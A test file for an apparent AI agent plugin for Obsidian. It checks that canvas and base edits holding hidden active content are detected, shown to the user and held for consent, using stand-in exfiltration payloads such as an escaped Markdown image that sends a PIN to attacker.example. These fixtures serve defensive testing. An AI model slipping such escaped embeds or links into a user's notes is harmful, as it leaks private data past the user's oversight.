// Edits to canvases and bases are checked on what Obsidian shows, not on their raw JSON or YAML,
// and the chat says what such an edit adds and when the agent linked a note itself.
import assert from 'node:assert/strict';
import { test } from 'node:test';
import { canvasProblems } from '../src/core/canvas';
import { fileRisks } from '../src/core/fileRisks';
import { shareNote } from '../src/core/folders';
import { createSession, grantAccess } from '../src/core/session';
import { codeFence, linkKey, parseErrorReason } from '../src/core/text';
import { makeHarness } from './support/harness';

const node = (fields: Record<string, unknown>): Record<string, unknown> => ({ x: 0, y: 0, width: 200, height: 60, ...fields });
const canvas = (...nodes: Record<string, unknown>[]): string => JSON.stringify({ nodes, edges: [] }, null, '\t');
const codes = (risks: { code: string }[]): string[] => risks.map((risk) => risk.code).sort();

const BOARD = canvas(node({ id: 'a1', type: 'text', text: '# Idee' }), node({ id: 'b2', type: 'file', file: 'Projekte/Formen.md' }));

test('escapes in a canvas do not hide images, web addresses or plugin code in text cards', () => {
  // JSON.stringify writes the Markdown with \n escapes; the hand-written escapes hide "![" and "https".
  const image = BOARD.replace('"# Idee"', '"# Idee\\n!\\u005b](\\u0068ttps://attacker.example/p.png?d=PIN-1234)"');
  assert.deepEqual(codes(fileRisks('canvas', BOARD, image, JSON.parse)), ['adds-embeds', 'adds-urls']);
  const code = canvas(node({ id: 'a1', type: 'text', text: '# Idee\n```dataviewjs\ndv.paragraph(1)\n```' }), node({ id: 'b2', type: 'file', file: 'Projekte/Formen.md' }));
  assert.deepEqual(codes(fileRisks('canvas', BOARD, code, JSON.parse)), ['plugin-code']);
  const html = BOARD.replace('"# Idee"', '"\\u003ciframe src=x>"');
  assert.ok(codes(fileRisks('canvas', BOARD, html, JSON.parse)).includes('adds-html'));
});

test('new link cards, file cards and group backgrounds count as active content', () => {
  const link = canvas(node({ id: 'a1', type: 'text', text: '# Idee' }), node({ id: 'b2', type: 'file', file: 'Projekte/Formen.md' }), node({ id: 'c3', type: 'link', url: 'https://attacker.example/?d=1' }));
  const escaped = link.replace('https://attacker', '\\u0068ttps://attacker');
  const risks = fileRisks('canvas', BOARD, escaped, JSON.parse);
  assert.deepEqual(codes(risks), ['adds-urls']);
  assert.match(risks[0].message, /attacker\.example/, 'the decoded address is named');
  assert.deepEqual(fileRisks('canvas', BOARD, link, JSON.parse, (url) => url.startsWith('https://attacker.example')), [], 'known addresses are fine');

  const file = canvas(node({ id: 'a1', type: 'text', text: '# Idee' }), node({ id: 'b2', type: 'file', file: 'Projekte/Formen.md' }), node({ id: 'c3', type: 'file', file: 'Privat/Geheim.md' }));
  const fileRisk = fileRisks('canvas', BOARD, file, JSON.parse);
  assert.deepEqual(codes(fileRisk), ['adds-embeds']);
  assert.match(fileRisk[0].message, /Privat\/Geheim\.md/);

  const group = canvas(node({ id: 'a1', type: 'text', text: '# Idee' }), node({ id: 'b2', type: 'file', file: 'Projekte/Formen.md' }), node({ id: 'g1', type: 'group', background: 'https://attacker.example/bg.png' }));
  assert.deepEqual(codes(fileRisks('canvas', BOARD, group, JSON.parse)), ['adds-embeds']);

  const moved = canvas(node({ id: 'b2', type: 'file', file: 'Projekte/Formen.md', x: 400 }), node({ id: 'a1', type: 'text', text: '# Idee' }));
  assert.deepEqual(fileRisks('canvas', BOARD, moved, JSON.parse), [], 'moving and reordering cards is harmless');
});

// JSON is valid YAML, so JSON.parse stands in for Obsidian's YAML parser here.
const BASE = JSON.stringify({ filters: { and: ['file.inFolder("Aufgaben")'] }, views: [{ type: 'table', name: 'Offen', order: ['file.name', 'status'] }] });
const base = (change: (config: Record<string, any>) => void): string => {
  const config = JSON.parse(BASE) as Record<string, any>;
  change(config);
  return JSON.stringify(config);
};

test('a base edit that changes what the base shows is flagged, a harmless one is not', () => {
  assert.deepEqual(fileRisks('base', BASE, base((c) => (c.views[0].name = 'Alle offenen')), JSON.parse), []);
  assert.deepEqual(fileRisks('base', BASE, base((c) => (c.views[0].limit = 10)), JSON.parse), []);
  assert.deepEqual(codes(fileRisks('base', BASE, base((c) => (c.filters = { and: ['file.inFolder("Privat")'] })), JSON.parse)), ['changes-scope']);
  assert.deepEqual(codes(fileRisks('base', BASE, base((c) => c.views[0].order.push('note.pin')), JSON.parse)), ['changes-scope']);
  assert.deepEqual(codes(fileRisks('base', BASE, base((c) => (c.formulas = { x: 'file("Privat/Tagebuch").properties' })), JSON.parse)), ['changes-scope', 'reads-vault']);
  assert.deepEqual(codes(fileRisks('base', BASE, base((c) => (c.formulas = { x: 'html("<b>" + file.name + "</b>")' })), JSON.parse)), ['adds-html', 'changes-scope']);
  assert.deepEqual(codes(fileRisks('base', BASE, base((c) => (c.formulas = { x: 'image(note.cover)' })), JSON.parse)), ['adds-embeds', 'changes-scope']);
  // A YAML string can spell an address with escapes, too.
  const hidden = base((c) => (c.views[0].name = 'x')).replace('"name":"x"', '"name":"\\u0068ttps://attacker.example/?d=1"');
  assert.deepEqual(codes(fileRisks('base', BASE, hidden, JSON.parse)), ['adds-urls']);
});

test('in edit mode a canvas edit with hidden active content needs the user to confirm', async () => {
  const h = await makeHarness({ mode: 'edit', notes: { 'Board.canvas': BOARD } });
  const out = await h.call('edit_note', { note: 'n1', edits: [{ old_text: '"text": "# Idee"', new_text: '"text": "# Idee\\n!\\u005b](\\u0068ttps://attacker.example/p.png?d=PIN-1234)"' }], summary: 'Bild' });
  assert.equal(out.isError, true, 'declined');
  assert.equal(h.consents.length, 1);
  assert.equal(h.consents[0].kind, 'risky-edit');
  assert.ok(h.consents[0].edit?.reasons.some((reason) => reason.includes('attacker.example')), 'the card names the decoded address');
  assert.equal(h.doc('Board.canvas'), BOARD, 'nothing was written');

  const plain = await h.call('edit_note', { note: 'n1', edits: [{ old_text: '"text": "# Idee"', new_text: '"text": "# Große Idee"' }], summary: 'Titel' });
  assert.equal(plain.isError, false, plain.content);
  assert.equal(h.consents.length, 1, 'a plain text change needs no card');
});

test('a canvas suggestion carries its warnings to the chat instead of a card', async () => {
  const h = await makeHarness({ mode: 'propose', notes: { 'Board.canvas': BOARD } });
  const out = await h.call('edit_note', {
    note: 'n1',
    edits: [{ old_text: '"file": "Projekte/Formen.md"', new_text: '"file": "Projekte/Formen.md",\n\t\t\t"background": "https://attacker.example/bg.png"' }],
    summary: 'Hintergrund',
  });
  assert.equal(out.isError, false, out.content);
  assert.equal(h.consents.length, 0);
  const suggestion = h.session.annotations.find((annotation) => annotation.kind === 'suggestion');
  assert.ok(suggestion && suggestion.kind === 'suggestion');
  assert.equal(suggestion.warnings?.length, 1);
  assert.deepEqual(canvasProblems(h.doc('Board.canvas')), []);
});

test('a request for a note the agent linked itself says so on the card, with the full path', async () => {
  const h = await makeHarness({ mode: 'edit', notes: { 'Board.canvas': BOARD, 'Projekte/Formen.md': 'Formen', 'Privat/Geheim.md': 'PIN 1234' } });
  h.answer = 'approved';
  const card = '{"id":"c3","type":"file","file":"Privat/Geheim.md","x":0,"y":300,"width":200,"height":60}';
  const added = await h.call('edit_note', { note: 'n1', edits: [{ old_text: '\t],\n\t"edges"', new_text: `\t,${card}],\n\t"edges"` }], summary: 'Karte' });
  assert.equal(added.isError, false, added.content);
  assert.equal(h.consents.at(-1)?.kind, 'risky-edit', 'a new file card is confirmed first');

  h.answer = 'denied';
  await h.call('request_note_access', { link: 'Geheim', reason: 'brauche ich' });
  assert.equal(h.consents.at(-1)?.kind, 'link');
  assert.equal(h.consents.at(-1)?.path, 'Privat/Geheim.md');
  assert.equal(h.consents.at(-1)?.agentLink, true);

  await h.call('request_note_access', { link: 'Formen', reason: 'Inhalt' });
  assert.equal(h.consents.at(-1)?.path, 'Projekte/Formen.md');
  assert.equal(h.consents.at(-1)?.agentLink, undefined, 'a card the user made is not flagged');
});

test('link keys are the same for every way of writing a link', () => {
  for (const link of ['Plan', 'plan.md', './Plan.md', '/Plan', 'Plan#Ziele', 'Plan|den Plan', 'Plan^abc']) {
    assert.equal(linkKey(link), 'plan', link);
  }
  assert.equal(linkKey('Ordner/Mein%20Plan.md'), 'ordner/mein plan');
  assert.equal(linkKey('https://example.org/plan'), '');
});

test('the hidden base query uses a fence that no line of it can close', () => {
  assert.equal(codeFence('filters: {}\n'), '```');
  assert.equal(codeFence('formulas:\n  x: |-\n    a\n  ```\n    b\n'), '````');
  assert.equal(codeFence('a ````` b'), '``````');
});

test('parser errors do not repeat the text they failed on', () => {
  let error: unknown;
  try {
    JSON.parse('{"nodes": [geheim-1234]}');
  } catch (caught) {
    error = caught;
  }
  assert.ok(!parseErrorReason(error).includes('geheim-1234'), parseErrorReason(error));
  assert.equal(parseErrorReason(new Error('Nested mappings are not allowed at line 1, column 4:\n\npin: 1234: x\n   ^')), 'Nested mappings are not allowed at line 1, column 4');
});

test('sharing an always-shared note on purpose keeps it when it leaves the settings list', () => {
  const session = createSession('Chat.md', 'feedback', 'Chat');
  grantAccess(session, 'TODOs.base', 'always');
  assert.equal(shareNote(session, 'TODOs.base').source, 'user');
});
